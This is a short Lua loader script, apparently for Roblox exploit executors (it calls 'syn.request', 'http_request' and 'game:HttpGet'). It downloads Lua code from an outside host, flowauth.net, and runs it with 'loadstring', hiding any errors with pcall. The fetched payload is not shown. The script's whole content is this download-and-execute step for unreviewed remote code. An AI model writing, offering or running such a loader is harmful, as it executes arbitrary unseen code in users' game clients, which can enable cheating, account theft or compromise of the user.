local url = "https://flowauth.net/v1/loaders/366f7b277bc500a734165295db2898c6.lua"
local req = request or http_request or (syn and syn.request)
local code = req and pcall(req, {Url = url, Method = "GET"}) and req({Url = url, Method = "GET"}).Body or game:HttpGet(url)
local fn = loadstring(code)
if fn then pcall(fn) end
